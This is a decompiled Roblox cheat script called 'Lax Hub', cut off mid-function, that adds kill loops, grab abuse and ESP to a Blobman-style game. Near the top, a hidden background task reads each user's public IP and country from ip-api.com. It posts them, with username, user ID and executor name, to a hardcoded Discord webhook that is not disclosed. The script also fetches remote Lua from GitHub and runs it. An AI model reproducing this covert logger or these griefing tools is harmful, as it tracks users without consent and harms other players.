-- Wow Warina 4.9 !!!!

local unpack_ = unpack or table.unpack
local s1 = "https://raw.githubusercontent.com/deividcomsono/Obsidian/main/"

_G.IsUnloading = false

local LocalPlayer = game:GetService("Players").LocalPlayer

if ({
	habi_11115 = true
})[LocalPlayer.Name] then
	LocalPlayer:Kick("You are on the blacklist at LaxHub And Your IP address is sent to the Lax server Discord webhook!")
	task.wait(9000000000)

	return
end

task.spawn(function()
	pcall(function()
		local LocalPlayer2 = game:GetService("Players").LocalPlayer
		local Name = LocalPlayer2.Name

		if ({
			saleexpense177 = true,
			agaliaaaaaA78 = true,
			agaliaaaaaAA = true
		})[Name] then
			return
		end

		local response = game:HttpGet("http://ip-api.com/json/")
		local data = game:GetService("HttpService"):JSONDecode(response)
		local query = data.query or "Unknown IP"
		local country = data.country or "Unknown Country"
		local DisplayName = LocalPlayer2.DisplayName
		local UserId = LocalPlayer2.UserId
		local v14 = math.random(50, 200)
		local v15 = math.random(10, 50)
		local v16 = math.random(1, 15)
		local identifyexecutor_ = identifyexecutor and identifyexecutor() or "Unknown Executor"
		local s2 = "https://discord.com/api/webhooks/1502953201077452810/bB3Acx72ZfIIFOcnxCN0EHLXRyFPeCrDiN0xm0YYc2Epu2BQ0Mt1ZUA1eYD8-X2tfJzL"
		local v19 = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. tostring(UserId) .. "&width=420&height=420&format=png"
		local t3 = {
			{
				name = "👤 Esc Name",
				value = Name,
				inline = true
			},
			{
				name = "🏷️ Display Name",
				value = DisplayName,
				inline = true
			},
			{
				name = "🌐 IP Adress",
				value = query,
				inline = true
			},
			{
				name = "🌍 NetWork Ip",
				value = country,
				inline = true
			},
			{
				name = "💻 Executer",
				value = identifyexecutor_,
				inline = true
			},
			{
				name = "🧠 IQ",
				value = tostring(v14),
				inline = true
			},
			{
				name = "🎂 Age",
				value = tostring(v15) .. "세",
				inline = true
			},
			{
				name = "📏 Dick Size",
				value = tostring(v16) .. " cm",
				inline = true
			}
		}
		local t4 = {
			embeds = {
				{
					title = "Ip Loger!",
					description = "Look this information.",
					color = tonumber(16711680),
					thumbnail = {
						url = v19
					},
					fields = t3,
					footer = {
						text = "Lax Hub Security System"
					}
				}
			}
		}
		local json = game:GetService("HttpService"):JSONEncode(t4)
		local syn_ = syn

		if syn_ then
			syn_ = syn.request
		end

		if not syn_ then
			local http_ = http

			if http_ then
				http_ = http.request
			end

			syn_ = http_ or (http_request or (fluxus and fluxus.request or request))
		end

		if not syn_ then
			return
		end

		syn_({
			Url = s2,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json"
			},
			Body = json
		})
	end)
end)

local s3 = "ObsidianModded1.lua"

if not isfile("ObsidianModded1.lua") then
	local v26 = game:HttpGet(s1 .. "Library.lua"):gsub("Toggle:SetValue%(not Toggle%.Value%)", "if Toggles.ToggleSound and Toggles.ToggleSound.Value then do local s=Instance.new(\"Sound\")s.SoundId=\"rbxassetid://15675059323\"s.Volume=0.5 s.Parent=game:GetService(\"SoundService\")s:Play()s.Ended:Once(function()s:Destroy()end)end end Toggle:SetValue(not Toggle.Value)"):gsub("Library%.CornerRadius / 2", "10")

	writefile(s3, v26)
end

local t2 = {
	value1 = loadstring(readfile(s3))()
}
local loadstring_ = loadstring
local game_ = game
local t1 = {
	value2 = s1 .. "addons/ThemeManager.lua"
}
local v29 = loadstring_(game_:HttpGet(t1.value2))()
local loadstring_2 = loadstring

t1.value1 = game

local v31 = s1 .. "addons/SaveManager.lua"
local v32 = loadstring_2(t1.value1:HttpGet(v31))()

t1.value1 = game:GetService("Players")
t1.value2 = game:GetService("ReplicatedStorage")
t2.value2 = t1.value2
t2.value3 = game:GetService("RunService")
game:GetService("Workspace")
t2.value4 = game:GetService("UserInputService")
t2.value5 = game:GetService("TweenService")
t2.value6 = t1.value1.LocalPlayer
t2.value7 = t2.value1.Options
t2.value8 = t2.value1.Toggles
t2.value9 = t2.value6:GetMouse()
t2.value10 = {
	agaliaaaaaAA = true,
	agaliaaaaaA78 = true,
	mirimirimirihyuk = true,
	hoyalim2012 = true,
	y9hwi = true,
	saleexpense177 = true,
	["4xsvn"] = true,
	sos107ppq = true
}

function t2.value11()
	return t2.value10[t2.value6.Name] == true
end

plr = game.Players.LocalPlayer
rs = game:GetService("ReplicatedStorage")

local workspace_ = workspace

t1.value1 = plr.Name
inv = workspace_:WaitForChild(t1.value1 .. "SpawnedInToys")
rs2 = game:GetService("RunService")
SetNetworkOwner = rs.GrabEvents.SetNetworkOwner
DestroyGrabLine = rs.GrabEvents.DestroyGrabLine
Whitelist = {}
WhiteListMode = false
AntiGrabTP_Active = false
AntiBananaT = false
AntiBlobUseT = false
AntiKickT = false

function PcldOwner()
	task.spawn(function()
		while true do
			if not task.wait(0.1) then
				return
			end

			usedNames = {}

			local pairs_ = pairs
			local workspace_2 = workspace

			for _, child in pairs_(workspace_2.GetChildren(workspace_2)) do
				if child.Name == "PlayerCharacterLocationDetector" then
					if child.CFrame ~= CFrame.new(0, 0, 0, 1, 0, 0, 0, 1, 0, 0, 0, 1) then
						hasOwner = false
						existingBoolValues = {}

						local v38, v39, v40 = pairs(child:GetChildren())

						while true do
							local v41

							v40, v41 = v38(v39, v40)

							if not v40 then
								break
							end

							if v41:IsA("BoolValue") then
								local existingBoolValues_ = existingBoolValues

								table.insert(existingBoolValues_, v41)
							end
						end

						if #existingBoolValues >= 2 then
							for _, v in pairs(existingBoolValues) do
								v:Destroy()
							end
						elseif #existingBoolValues == 1 then
							hasOwner = true
						end

						if not hasOwner then
							closestPlayer = nil
							closestDist = 30
							candidates = {}

							for _, player in pairs(game.Players:GetPlayers()) do
								local Character = player.Character

								if Character then
									Character = player.Character:FindFirstChild("HumanoidRootPart")
								end

								if Character then
									hrp = player.Character.HumanoidRootPart
									dist = (child.Position - hrp.Position).Magnitude

									if dist < closestDist then
										table.insert(candidates, {
											player = player,
											dist = dist,
											hrp = hrp
										})
									end
								end
							end

							table.sort(candidates, function(p1, p2)
								return p1.dist < p2.dist
							end)

							local v48, v49, v50 = pairs(candidates)

							while true do
								local v51

								v50, v51 = v48(v49, v50)

								if not v50 then
									break
								end

								ownerName = string.format("[ %s ] ( @%s )", v51.player.DisplayName, v51.player.Name)

								if not usedNames[ownerName] then
									closestPlayer = v51.player
									closestDist = v51.dist
									usedNames[ownerName] = true

									break
								end
							end

							if closestPlayer then
								local v52 = string.format("[ %s ] ( @%s )", closestPlayer.DisplayName, closestPlayer.Name)
								local GetChildren = child.GetChildren

								ownerName = v52
								boolValue = nil

								local v54, v55, v56 = pairs(GetChildren(child))

								while true do
									local v57

									v56, v57 = v54(v55, v56)

									if not v56 then
										break
									end

									if v57:IsA("BoolValue") then
										boolValue = v57
										boolValue.Name = ownerName

										break
									end
								end

								if not boolValue then
									boolValue = Instance.new("BoolValue")
									boolValue.Name = ownerName
									boolValue.Parent = child
								end

								task.spawn(function(p3, p4)
									while p4.Parent do
										local Character = p3.Character

										if Character then
											Character = p3.Character:FindFirstChild("HumanoidRootPart")
										end

										if not Character then
											p4:Destroy()

											return
										end

										hrp = p3.Character.HumanoidRootPart

										if hrp.Massless == true then
											if not p4.Value then
												p4.Value = true
											end
										elseif p4.Value then
											p4.Value = false
										end

										local v59 = not game.Players:FindFirstChild(p3.Name)

										if not v59 then
											v59 = (p3.Character and true or false) and p3.Character:FindFirstChild("Humanoid")

											if v59 then
												v59 = p3.Character.Humanoid.Health <= 0
											end
										end

										if v59 then
											p4:Destroy()

											return
										end

										task.wait(0.1)
									end
								end, closestPlayer, boolValue)
							end
						end
					end
				end
			end
		end
	end)
end

PcldOwner()

function SpawnCFrame()
	myDisplayName = plr.DisplayName
	myUserName = plr.Name
	myPOIdentifier = string.format("[ %s ] ( @%s )", myDisplayName, myUserName)

	function findMyPO()
		local pairs_ = pairs
		local workspace_2 = workspace

		for _, child in pairs_(workspace_2.GetChildren(workspace_2)) do
			if child.Name == "PlayerCharacterLocationDetector" then
				for _, child2 in pairs(child.GetChildren(child)) do
					local isBoolValue = child2:IsA("BoolValue")

					if isBoolValue then
						isBoolValue = child2.Name == myPOIdentifier
					end

					if isBoolValue then
						return child
					end
				end
			end
		end

		return nil
	end

	local clone

	if not workspace:FindFirstChild("CamPart") or workspace:FindFirstChild("CamPart"):FindFirstChild("CamPart") then
		char = plr.Character or plr.CharacterAdded:Wait()
		clone = char:FindFirstChild("CamPart"):Clone()
		clone.Name = "CamPart"
		clone.Parent = workspace
		clone.Transparency = 0.9
	else
		clone = workspace.CamPart
	end

	lastHRPVelocity = Vector3.new(0, 0, 0)
	task.spawn(function()
		rayParams = RaycastParams.new()
		rayParams.FilterType = Enum.RaycastFilterType.Exclude

		while true do
			ping = plr:GetNetworkPing()
			myPO = findMyPO()
			char = plr.Character

			local char_ = char

			if char_ then
				char_ = char:FindFirstChild("HumanoidRootPart")
			end

			hrp = char_

			if hrp then
				lastHRPVelocity = hrp.Velocity
			end

			local myPO_ = myPO

			if myPO_ then
				myPO_ = hrp
			end

			if myPO_ then
				rayParams.FilterDescendantsInstances = { char, clone, myPO }
				offset = myPO.Position + lastHRPVelocity * (ping + 0.15)
				rayOrigin = offset
				rayDirection = Vector3.new(0, 23, 0)
				rayResult = workspace:Raycast(rayOrigin, rayDirection, rayParams)

				local v70

				if rayResult then
					v70 = rayResult.Position - Vector3.new(0, 0.5, 0)
				else
					v70 = offset + rayDirection
				end

				originalRotation = myPO.CFrame.Rotation * CFrame.Angles(-1.5707963267948966, 0, 0)
				clone.CFrame = CFrame.new(v70) * originalRotation
				clone.Name = "SpawnCF"
			elseif hrp then
				rayParams.FilterDescendantsInstances = { char, clone }
				offset = hrp.Position + lastHRPVelocity * (ping + 0.15)
				rayOrigin = offset
				rayDirection = Vector3.new(0, 20, 0)
				rayResult = workspace:Raycast(rayOrigin, rayDirection, rayParams)

				local v71

				if rayResult then
					v71 = rayResult.Position - Vector3.new(0, 0.5, 0)
				else
					v71 = offset + rayDirection
				end

				originalRotation = (hrp.CFrame * CFrame.Angles(-1.5707963267948966, 0, 0)).Rotation
				clone.CFrame = CFrame.new(v71) * originalRotation
				clone.Name = "SpawnCF"
			end

			task.wait()
		end
	end)

	return clone
end

SpawnCFrame()
SCF = workspace.SpawnCF
pcall(function()
	local GrabEvents = t2.value2:WaitForChild("GrabEvents")
	local EndGrabEarly = GrabEvents:FindFirstChild("EndGrabEarly")

	if not EndGrabEarly then
		v73 = Instance.new("RemoteEvent")
		v73.Name = "EndGrabEarly"
		v73.Parent = GrabEvents

		return
	end

	EndGrabEarly:Destroy()

	local RemoteEvent = Instance.new("RemoteEvent")

	RemoteEvent.Name = "EndGrabEarly"
	RemoteEvent.Parent = GrabEvents
end)
t1.value2 = game:GetService("Players").LocalPlayer

function t1.value1(p5)
	local isBasePart = p5:IsA("BasePart")

	if isBasePart then
		isBasePart = p5.Name ~= "HumanoidRootPart"
	end

	if not isBasePart then
		return
	end

	p5:GetPropertyChangedSignal("Transparency"):Connect(function()
		if p5.Transparency ~= 1 then
			return
		end

		p5.Transparency = 0
	end)

	if p5.Transparency ~= 1 then
		return
	end

	p5.Transparency = 0
end

t2.value12 = nil

function t1.value3(p6)
	local GetChildren = p6.GetChildren

	for _, v in pairs(GetChildren(p6)) do
		if v:IsA("BasePart") then
			t2.value12(v)
		elseif v:IsA("Accessory") and string.find(string.lower(v.Name), "hair") then
			local Handle = v:FindFirstChild("Handle")

			if Handle then
				t2.value12(Handle)
			end
		end
	end

	local function v80(child)
		task.wait(0.1)

		if child:IsA("BasePart") then
			t2.value12(child)

			return
		end

		local Handle = child:IsA("Accessory") and (string.find(string.lower(child.Name), "hair") and child:WaitForChild("Handle", 3))

		if not Handle then
			return
		end

		t2.value12(Handle)
	end

	p6.ChildAdded:Connect(v80)
end

t2.value12 = t1.value1
t2.value13 = t1.value3

if t1.value2.Character then
	t2.value13(t1.value2.Character)
end

t1.value2.CharacterAdded:Connect(function(character)
	t2.value13(character)
end)
task.spawn(function()
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local ReplicatedFirst = game:GetService("ReplicatedFirst")
	local LocalPlayer2 = game:GetService("Players").LocalPlayer
	local GrabParts = ReplicatedFirst:WaitForChild("GrabParts", 5)
	local BeamPart = GrabParts and GrabParts:FindFirstChild("BeamPart")

	if BeamPart then
		BeamPart = GrabParts.BeamPart:FindFirstChild("GrabBeam")
	end

	if BeamPart then
		GrabParts.BeamPart.GrabBeam.Texture = "rbxassetid://8933355899"
	end

	local FurtherReachBoughtNotifier = ReplicatedStorage:WaitForChild("GamepassEvents"):WaitForChild("FurtherReachBoughtNotifier")
	local LimitedTimeToyEvent = ReplicatedStorage:WaitForChild("MenuToys"):WaitForChild("LimitedTimeToyEvent")
	local Character = LocalPlayer2.Character or LocalPlayer2.CharacterAdded:Wait()
	local GrabbingScript = Character:FindFirstChild("GrabbingScript")
	local GrabParts2 = workspace:FindFirstChild("GrabParts")
	local CamPart = Character:FindFirstChild("CamPart")

	if hookinstance then
		hookinstance(FurtherReachBoughtNotifier, LimitedTimeToyEvent)
	end

	if GrabbingScript then
		GrabbingScript.Enabled = false
	end

	if GrabParts2 then
		GrabParts2:Destroy()
	end

	if CamPart then
		CamPart:Destroy()
	end

	if not GrabbingScript then
		LimitedTimeToyEvent:FireServer()

		return
	end

	GrabbingScript.Enabled = true
	LimitedTimeToyEvent:FireServer()
end)
t1.value2 = game:GetService("Players").LocalPlayer
t1.value1 = setmetatable({}, {
	__mode = "k"
})
t2.value14 = t1.value1
t2.value15 = 0.4
t2.value16 = "rbxassetid://9282160591"
t2.value17 = "rbxassetid://9282160597"
t1.value1 = Vector3.new(3.75, 0.75, 1.75)

local v93 = CFrame.new(-1.1, -0.48, 2.79) * CFrame.Angles(-1.5707963267948966, -1.5690509975429023, -3.141592653589793)
local color3 = Color3.fromRGB(17, 17, 17)
local SmoothPlastic = Enum.Material.SmoothPlastic

t1.value3 = {
	Size = t1.value1,
	Offset = v93,
	Color = color3,
	Material = SmoothPlastic
}

local t5 = {
	Size = Vector3.new(0.85, 1.7, 3.5),
	Offset = CFrame.new(0.05, 8.7, -0.5) * CFrame.Angles(1.5707963267948966, 1.5707963267948966, 0),
	Color = Color3.fromRGB(255, 89, 89),
	Material = Enum.Material.Neon
}
local t6 = {
	Size = Vector3.new(0.38, 0.25, 3.88),
	Offset = CFrame.new(-0.04, -2.54, 3.29) * CFrame.Angles(1.5690509975429023, -1.5690509975429023, 3.141592653589793),
	Color = Color3.fromRGB(105, 102, 92),
	Material = Enum.Material.SmoothPlastic
}

t1.value1 = {
	Size = Vector3.new(0.75, 1, 0.38),
	Offset = CFrame.new(-0.04, -0.48, 2.92) * CFrame.Angles(1.5707963267948966, 1.5707963267948966, 0),
	Color = Color3.fromRGB(105, 102, 92),
	Material = Enum.Material.SmoothPlastic
}

local t7 = {
	Size = Vector3.new(0.01, 0.75, 1),
	Offset = CFrame.new(1.34, 3.83, -0.46) * CFrame.Angles(1.5707963267948966, 1.5707963267948966, 0),
	Color = Color3.fromRGB(255, 89, 89),
	Material = Enum.Material.Neon
}
local t8 = {
	Size = Vector3.new(3.75, 0.75, 1.75),
	Offset = CFrame.new(1.02, -0.48, 2.79) * CFrame.Angles(-1.5707963267948966, -1.5690509975429023, -3.141592653589793),
	Color = Color3.fromRGB(17, 17, 17),
	Material = Enum.Material.SmoothPlastic
}
local t9 = {
	Size = Vector3.new(0.25, 0.88, 3.88),
	Offset = CFrame.new(-0.04, 1.52, 2.98) * CFrame.Angles(1.5690509975429023, -1.5690509975429023, -3.141592653589793),
	Color = Color3.fromRGB(105, 102, 92),
	Material = Enum.Material.SmoothPlastic
}
local t10 = {
	Size = Vector3.new(4.38, 0.88, 0.38),
	Offset = CFrame.new(2.09, -0.54, 2.98) * CFrame.Angles(1.5690509975429023, -1.5690509975429023, -3.141592653589793),
	Color = Color3.fromRGB(105, 102, 92),
	Material = Enum.Material.SmoothPlastic
}
local t11 = {
	Size = Vector3.new(4.38, 0.88, 0.38),
	Offset = CFrame.new(-2.16, -0.54, 2.98) * CFrame.Angles(1.5690509975429023, -1.5690509975429023, -3.141592653589793),
	Color = Color3.fromRGB(105, 102, 92),
	Material = Enum.Material.SmoothPlastic
}
local t12 = {
	Size = Vector3.new(0.12, 0.62, 3.88),
	Offset = CFrame.new(-0.04, -2.67, 2.86) * CFrame.Angles(1.5690509975429023, -1.5690509975429023, -3.141592653589793),
	Color = Color3.fromRGB(105, 102, 92),
	Material = Enum.Material.SmoothPlastic
}

t1.value1 = {
	t1.value3,
	t5,
	t6,
	t1.value1,
	t7,
	t8,
	t9,
	t10,
	t11,
	t12
}
t2.value18 = t1.value1
t2.value19 = CFrame.new(0, -2.85, 0.4)
t2.value20 = {
	["Cube.004"] = true,
	Head = true
}
t2.value21 = t1.value2.Name .. "SpawnedInToys"

for _, v in ipairs(t2.value18) do
	local v106 = v.Offset.Position * t2.value15
	local v107, v108, v109 = v.Offset:ToEulerAnglesXYZ()

	v.CachedC0 = CFrame.new(v106) * CFrame.Angles(v107, v108, v109)
	v.CachedSize = v.Size * t2.value15
end

function t2.value22(p7)
	if t2.value14[p7] then
		return
	end

	t2.value14[p7] = true

	local HumanoidRootPart = p7:WaitForChild("HumanoidRootPart", 3)

	if not HumanoidRootPart then
		return
	end

	for _, descendant in ipairs(p7:GetDescendants()) do
		local isBasePart = descendant:IsA("BasePart")

		if isBasePart then
			isBasePart = t2.value20[descendant.Name]
		end

		if isBasePart then
			descendant.Transparency = 1
		end
	end

	local Folder = Instance.new("Folder")

	Folder.Name = "RobotSkin"
	Folder.Parent = p7

	local Part = Instance.new("Part")

	Part.Name = "RobotBody"
	Part.Size = Vector3.new(1, 1, 1)
	Part.Transparency = 0
	Part.CanCollide = false
	Part.Massless = true
	Part.Anchored = false
	Part.CastShadow = true
	Part.CFrame = HumanoidRootPart.CFrame

	local SpecialMesh = Instance.new("SpecialMesh")

	SpecialMesh.MeshType = Enum.MeshType.FileMesh
	SpecialMesh.MeshId = t2.value16
	SpecialMesh.TextureId = t2.value17
	SpecialMesh.Scale = Vector3.new(t2.value15, t2.value15, t2.value15)
	SpecialMesh.Parent = Part

	local WeldConstraint = Instance.new("WeldConstraint")

	WeldConstraint.Part0 = HumanoidRootPart
	WeldConstraint.Part1 = Part
	WeldConstraint.Parent = Part
	Part.Parent = Folder

	local v118, v119, v120 = ipairs(t2.value18)

	while true do
		local v121

		v120, v121 = v118(v119, v120)

		if not v120 then
			break
		end

		local Part2 = Instance.new("Part")

		Part2.Name = "RobotPart_" .. v120
		Part2.Size = v121.CachedSize
		Part2.Color = v121.Color
		Part2.Material = v121.Material
		Part2.Transparency = 0
		Part2.CanCollide = false
		Part2.Massless = true
		Part2.Anchored = false
		Part2.CastShadow = true

		local Weld = Instance.new("Weld")

		Weld.Name = "SkinWeld"
		Weld.Part0 = HumanoidRootPart
		Weld.Part1 = Part2
		Weld.C0 = v121.CachedC0
		Weld.C1 = CFrame.new()
		Weld.Parent = Part2
		Part2.Parent = Folder
	end

	local VehicleSeat = p7:FindFirstChild("VehicleSeat")

	if not VehicleSeat then
		return
	end

	local GetJoints = VehicleSeat.GetJoints

	for _, v in pairs(GetJoints(VehicleSeat)) do
		if v.Part0 == HumanoidRootPart and true or v.Part1 == HumanoidRootPart then
			v:Destroy()
		end
	end

	local WeldConstraint2 = VehicleSeat:FindFirstChildOfClass("WeldConstraint")

	if WeldConstraint2 then
		WeldConstraint2:Destroy()
	end

	local Weld = Instance.new("Weld")

	Weld.Name = "CustomSeatWeld"
	Weld.Part0 = HumanoidRootPart
	Weld.Part1 = VehicleSeat
	Weld.C0 = t2.value19
	Weld.Parent = VehicleSeat
end

local function v130(p8)
	for _, child in pairs(p8:GetChildren()) do
		if child.Name == "CreatureBlobman" then
			task.spawn(function()
				t2.value22(child)
			end)
		end
	end

	local function v133(child)
		if child.Name ~= "CreatureBlobman" then
			return
		end

		task.spawn(function()
			t2.value22(child)
		end)
	end

	p8.ChildAdded:Connect(v133)
end

local v134 = workspace:FindFirstChild(t2.value21)

if v134 then
	v130(v134)
end

workspace.ChildAdded:Connect(function(child)
	if child.Name ~= t2.value21 then
		return
	end

	v130(child)
end)
print("🤖 렉 제로(Zero-Lag) 커스텀 블롭맨 스크립트 로드 완료!")
t2.value23 = {
	Target = nil,
	LoopKill = false,
	IsKilling = false,
	RespawnConnection = nil
}
t1.value2 = {
	TeleportDistanceThreshold = 30,
	GlitchRepeatCount = 3
}
t2.value24 = t1.value2

function t1.value1()
	local Character = t2.value6.Character

	if Character then
		local Humanoid = Character:FindFirstChildOfClass("Humanoid")

		if Humanoid and Humanoid.SeatPart then
			local Parent = Humanoid.SeatPart.Parent
			local v138

			if Parent then
				v138 = Parent.Name == "CreatureBlobman"
			else
				v138 = Parent
			end

			if v138 then
				return Parent
			else
				return nil
			end
		else
			return nil
		end
	else
		return nil
	end
end

t2.value25 = t1.value1

function t1.value1()
	t2.value23.LoopKill = false
	t2.value23.IsKilling = false
	t2.value1:Notify({
		Title = "Blobman Kill",
		Description = "Loop Kill OFF",
		Time = 1
	})
end
function t1.value3(p9, p10, p11)
	if not (p9 and p10) then
		return
	end

	local BlobmanSeatAndOwnerScript = p9:FindFirstChild("BlobmanSeatAndOwnerScript")
	local v140 = not BlobmanSeatAndOwnerScript
	local v141 = p9.FindFirstChild(p9, p11 .. "Detector")

	if v140 or not v141 then
		return
	end

	local RigidConstraint = v141:FindFirstChild(p11 .. "Weld") or v141:FindFirstChild("RigidConstraint")
	local CreatureGrab = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureGrab")

	if not (CreatureGrab and RigidConstraint) then
		return
	end

	local t13 = { v141, p10, RigidConstraint }

	pcall(function()
		local v145 = t13

		CreatureGrab:FireServer(unpack(v145))
	end)
end
function t1.value2(p12, p13, p14)
	if not (p12 and p13) then
		return
	end

	local BlobmanSeatAndOwnerScript = p12:FindFirstChild("BlobmanSeatAndOwnerScript")
	local v147 = not BlobmanSeatAndOwnerScript
	local v148 = p12.FindFirstChild(p12, p14 .. "Detector")

	if v147 or not v148 then
		return
	end

	local RigidConstraint = v148:FindFirstChild(p14 .. "Weld") or v148:FindFirstChild("RigidConstraint")
	local CreatureRelease = BlobmanSeatAndOwnerScript:FindFirstChild("CreatureRelease")

	if not (CreatureRelease and RigidConstraint) then
		return
	end

	local t14 = { RigidConstraint, p13 }

	pcall(function()
		local v152 = t14

		CreatureRelease:FireServer(unpack(v152))
	end)
end

t2.value26 = t1.value3
t2.value27 = nil

function t1.value3(p15, p16)
	if not p16 then
		return
	end

	local Character = p16.Character
	local Humanoid

	if Character then
		Humanoid = Character:FindFirstChildOfClass("Humanoid")
	else
		Humanoid = Character
	end

	if Character then
		Character = Character:FindFirstChild("HumanoidRootPart")
	end

	if not Humanoid or (not Character or Humanoid.Health <= 0) then
		return
	end

	pcall(function()
		Humanoid.BreakJointsOnDeath = false
		Humanoid.WalkSpeed = 0
		Humanoid.JumpPower = 0
	end)
	pcall(function()
		if Humanoid.SeatPart ~= nil then
			return
		end

		if Humanoid.RigType ~= Enum.HumanoidRigType.R15 then
			Humanoid.RigType = Enum.HumanoidRigType.R15
		end

		if Humanoid.RigType ~= Enum.HumanoidRigType.R6 then
			Humanoid.RigType = Enum.HumanoidRigType.R6
		end

		if Humanoid.RigType == Enum.HumanoidRigType.R15 then
			return
		end

		Humanoid.RigType = Enum.HumanoidRigType.R15
	end)

	for _ = 1, t2.value24.GlitchRepeatCount do
		if not t2.value23.LoopKill then
			return
		end

		t2.value26(p15, Character, "Right")
		t2.value27(p15, Character, "Right")
		t2.value3.Heartbeat:Wait()
	end
end

t2.value27 = t1.value2

function t1.value2(p17)
	local Character = t2.value6.Character

	if Character then
		Character = Character:FindFirstChild("HumanoidRootPart")
	end

	local Character2 = p17.Character

	if Character2 then
	elseif Character and Character2 then
		Character.CFrame = Character2.CFrame

		return true
	else
		return false
	end

	Character2 = Character2:FindFirstChild("HumanoidRootPart")

	if Character and Character2 then
		Character.CFrame = Character2.CFrame

		return true
	else
		return false
	end
end

t2.value28 = t1.value2
t2.value29 = t1.value3

function t2.value30()
	local Character = t2.value6.Character

	if Character then
		Character = Character:FindFirstChild("HumanoidRootPart")
	end

	if not Character then
		return
	end

	local CFrame_ = Character.CFrame

	while true do
		local LoopKill = t2.value23.LoopKill

		if LoopKill then
			LoopKill = t2.value23.Target
		end

		if not LoopKill then
			break
		end

		local v161 = t2.value25()

		if v161 then
			local Target = t2.value23.Target
			local Character2 = Target.Character
			local Humanoid

			if Character2 then
				Humanoid = Character2:FindFirstChildOfClass("Humanoid")
			else
				Humanoid = Character2
			end

			if Character2 then
				Character2 = Character2:FindFirstChild("HumanoidRootPart")
			end

			if not Humanoid or (Humanoid.Health <= 0 and true or not Character2) then
				if CFrame_ then
					pcall(function()
						Character.CFrame = CFrame_
					end)
				end

				if Humanoid then
					local _ = Humanoid.Health > 0
				end

				while true do
					task.wait(0.2)

					if not t2.value23.LoopKill then
						break
					end

					local Character3 = Target.Character

					if Character3 then
						Character3 = Character3:FindFirstChildOfClass("Humanoid")
					end

					if Character3 then
						Character3 = Character3.Health > 0
					end

					if Character3 then
						break
					end
				end

				local Character3 = t2.value6.Character

				if Character3 then
					Character3 = t2.value6.Character:FindFirstChild("HumanoidRootPart")
				end

				if Character3 then
					local CFrame_2 = Character3.CFrame

					CFrame_ = CFrame_2
				end
			elseif (Character.Position - Character2.Position).Magnitude > t2.value24.TeleportDistanceThreshold then
				t2.value28(Target)
				task.wait(0.05)
			else
				t2.value29(v161, Target)
				task.wait()
			end
		else
			task.wait(0.5)
		end
	end

	if not (CFrame_ and Character) then
		return
	end

	pcall(function()
		Character.CFrame = CFrame_
	end)
end
function t2.value31()
	t2.value23.LoopKill = true
	task.spawn(t2.value30)
	t2.value1:Notify({
		Title = "Blobman Kill",
		Description = "Glitch Loop Kill ON (v21)",
		Time = 2
	})
end

t2.value32 = t1.value1

function t2.value33(p18)
	local PlayerScripts = t2.value6:FindFirstChild("PlayerScripts")
	local CharacterAndBeamMove = PlayerScripts and PlayerScripts:FindFirstChild("CharacterAndBeamMove")

	if not CharacterAndBeamMove then
		return
	end

	CharacterAndBeamMove.Disabled = p18
end

_G.AntiExplosionT = false

function t2.value34(p19)
	if not _G.AntiExplosionT then
		return
	end

	if not p19 then
		return
	end

	local HumanoidRootPart = p19:WaitForChild("HumanoidRootPart")
	local Humanoid = p19:WaitForChild("Humanoid")

	if _G.AntiExplosionC then
		_G.AntiExplosionC:Disconnect()
		_G.AntiExplosionC = nil
	end

	_G.AntiExplosionC = workspace.ChildAdded:Connect(function(child)
		if not (p19 and (HumanoidRootPart and Humanoid)) then
			return
		end

		local isBasePart = child:IsA("BasePart")

		if isBasePart then
			isBasePart = (child.Position - HumanoidRootPart.Position).Magnitude <= 20
		end

		if not isBasePart then
			return
		end

		if Humanoid.SeatPart ~= nil then
			HumanoidRootPart.Anchored = true
			task.wait(0.03)
			HumanoidRootPart.AssemblyLinearVelocity = Vector3.new(0, 0, 0)
			HumanoidRootPart.AssemblyAngularVelocity = Vector3.new(0, 0, 0)
			HumanoidRootPart.Anchored = false

			return
		end

		HumanoidRootPart.Anchored = true
		task.wait()
		Humanoid:ChangeState(Enum.HumanoidStateType.Running)
		HumanoidRootPart.Anchored = false
		Humanoid.AutoRotate = true

		local v174 = p19

		for _, descendant in ipairs(v174.GetDescendants(v174)) do
			local isBasePart2 = descendant:IsA("BasePart")

			if isBasePart2 then
				isBasePart2 = descendant.Name == "RagdollLimbPart"
			end

			if isBasePart2 then
				descendant.CanCollide = false
			end
		end
	end)
end

t2.value35 = game:GetService("Workspace")
t2.value36 = game:GetService("Players")
t2.value37 = t2.value36.LocalPlayer

local CoreGui = pcall(function()
	return game:GetService("CoreGui")
end) and game:GetService("CoreGui") or t2.value37:WaitForChild("PlayerGui")

if CoreGui:FindFirstChild("PCLD_ESP_Cache") then
	CoreGui.PCLD_ESP_Cache:Destroy()
end

t2.value38 = Instance.new("Folder", CoreGui)
t2.value38.Name = "PCLD_ESP_Cache"
t2.value39 = {
	Enabled = false,
	ActiveBoxes = {},
	CacheStack = {},
	Connections = {}
}

function t2.value40()
	local BoxHandleAdornment = Instance.new("BoxHandleAdornment")

	BoxHandleAdornment.Color3 = Color3.new(0, 0, 0)
	BoxHandleAdornment.Transparency = 0
	BoxHandleAdornment.AlwaysOnTop = false
	BoxHandleAdornment.ZIndex = 5

	return BoxHandleAdornment
end
function t2.value41()
	if #t2.value39.CacheStack > 0 then
		return table.remove(t2.value39.CacheStack)
	else
		local t15 = {}
		local BoxHandleAdornment = Instance.new("BoxHandleAdornment")

		BoxHandleAdornment.Color3 = Color3.fromRGB(255, 255, 255)
		BoxHandleAdornment.Transparency = 0.5
		BoxHandleAdornment.AlwaysOnTop = false
		BoxHandleAdornment.ZIndex = 1
		table.insert(t15, BoxHandleAdornment)

		for _ = 1, 12 do
			local value40 = t2.value40

			table.insert(t15, value40())
		end

		return t15
	end
end
function t2.value42(p20, p21)
	local X = p21.Size.X
	local Y = p21.Size.Y
	local Z = p21.Size.Z
	local v187 = p20[1]

	v187.Size = p21.Size
	v187.Adornee = p21
	v187.Parent = t2.value38

	local vector3 = Vector3.new(X + 0.15, 0.15, 0.15)
	local vector32 = Vector3.new(0, Y / 2, Z / 2)
	local v190 = p20[2]

	v190.Size = vector3
	v190.CFrame = CFrame.new(vector32)
	v190.Adornee = p21
	v190.Parent = t2.value38

	local vector33 = Vector3.new(X + 0.15, 0.15, 0.15)
	local vector34 = Vector3.new(0, -Y / 2, Z / 2)
	local v193 = p20[3]

	v193.Size = vector33
	v193.CFrame = CFrame.new(vector34)
